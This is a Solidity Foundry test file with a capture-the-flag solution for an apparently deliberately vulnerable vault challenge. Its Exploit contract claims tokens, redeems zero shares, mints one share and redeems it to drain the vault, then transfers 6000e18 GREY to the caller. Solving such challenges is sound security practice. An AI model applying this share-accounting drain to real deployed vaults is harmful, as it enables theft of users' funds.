// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";
import {Setup as RationalSetup} from "../src/Setup.sol";
// import {RationalVault} from "../src/Vault.sol";





contract Solution is Test {

   
    RationalSetup  setup;
    Exploit exploit;


        function testSolvedChallenge() public{
            setup = new RationalSetup();
        exploit = new Exploit(setup);
        exploit.solve();

        assertTrue(setup.isSolved());
        

    } 

}


contract Exploit {
    RationalSetup setup;

    constructor(RationalSetup _setup) {
        setup = _setup;
    }

    function solve() external {
        // Claim 1000 GREY
        setup.claim();
        
        // Redeem 0 shares
        setup.vault().redeem(0);

        // Mint 1 share
        setup.grey().approve(address(setup.vault()), 1);
        setup.vault().mint(1);

        // Redeem 1 share to withdraw all assets from the vault
        setup.vault().redeem(1);

        // Transfer all GREY to msg.sender
        setup.grey().transfer(msg.sender, 6000e18);
    }
}